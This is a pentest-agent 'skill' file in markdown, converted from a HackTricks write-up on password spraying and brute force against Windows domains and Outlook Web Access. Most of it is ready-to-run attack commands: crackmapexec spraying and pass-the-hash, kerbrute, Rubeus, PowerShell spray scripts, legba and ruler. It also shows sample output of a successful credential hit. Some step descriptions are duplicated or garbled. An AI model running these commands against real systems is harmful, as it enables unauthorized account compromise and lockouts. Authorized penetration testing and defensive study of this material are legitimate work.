---
id: challenge-password-spraying-brute-force-a5721c
name: Password Spraying / Brute Force
description: Once you have found several valid usernames you can try the most common passwords (keep in mind the password policy of the environment) with each of the discovered users.\ By default the minimum password length is 7. Lists of common usernames could also be useful: https://github.com/insidetrust/statistically-likely-usernames Notice that you could lockout some accounts if you try several wrong passwords (by default more than 10).
category: web
triggers: [password spraying brute force, path_traversal, unknown, password, spraying, brute, force]
tools: [python]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-4f356709f2fb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec]
---
# Password Spraying / Brute Force

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-4f356709f2fb.json` (`TECH-EF5BCF80CA554D74`)
**Source validation:** `imported`

## When to use

- Password Spraying / Brute Force
- path_traversal
- Unknown

## Steps

### 1. Get password policy

If you have some user credentials or a shell as a domain user you can get the password policy with:

```bash
# From Linux
crackmapexec  -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P 

rpcclient -U "" -N {target_ip};
rpcclient $>querydominfo

ldapsearch -h {target_ip} -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### 2. Exploitation from Linux (or all)

Using crackmapexec: Using kerbrute (Go) spray _(you can indicate number of attempts to avoid lockouts):_ Using kerbrute (python) - NOT RECOMMENDED SOMETIMES DOESN'T WORK With the scanner/smb/smb_login module of Metasploit: Using rpcclient:

```bash
crackmapexec smb  -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth {target_ip}/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

### 3. Exploitation from Linux (or all) (command 2)

Using crackmapexec: Using kerbrute (Go) spray _(you can indicate number of attempts to avoid lockouts):_ Using kerbrute (python) - NOT RECOMMENDED SOMETIMES DOESN'T WORK With the scanner/smb/smb_login module of Metasploit: Using rpcclient:

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc {target_ip}] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc {target_ip}] passwords.lst thoffman
```

### 4. Exploitation from Linux (or all) (command 3)

Using crackmapexec: Using kerbrute (Go) spray _(you can indicate number of attempts to avoid lockouts):_ Using kerbrute (python) - NOT RECOMMENDED SOMETIMES DOESN'T WORK With the scanner/smb/smb_login module of Metasploit: Using rpcclient:

```bash
spray.sh -smb
```

### 5. From Windows

With Rubeus version with brute module: With Invoke-DomainPasswordSpray (It can generate users from the domain by default and it will get the password policy from the domain and limit tries according to it): With Invoke-SprayEmptyPassword.ps1

```bash
# with a list of users
.\Rubeus.exe brute /users: /passwords: /domain: /outfile:

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords: /outfile:
```

**Expected:** Invoke-SprayEmptyPassword

### 6. From Windows (command 2)

With Rubeus version with brute module: With Invoke-DomainPasswordSpray (It can generate users from the domain by default and it will get the password policy from the domain and limit tries according to it): With Invoke-SprayEmptyPassword.ps1

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

**Expected:** Invoke-SprayEmptyPassword

### 7. Brute Force

{% code overflow="wrap" %}

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### 8. Outlook Web Access

There are multiples tools for password spraying outlook. With MSF Owa\_login with MSF Owa\_ews\_login With Ruler (reliable!) With DomainPasswordSpray (Powershell) With MailSniper (Powershell) To use any of these tools, you need a user list and a password / a small list of passwords to spray.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Placeholders to review

`DOMAIN_NAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
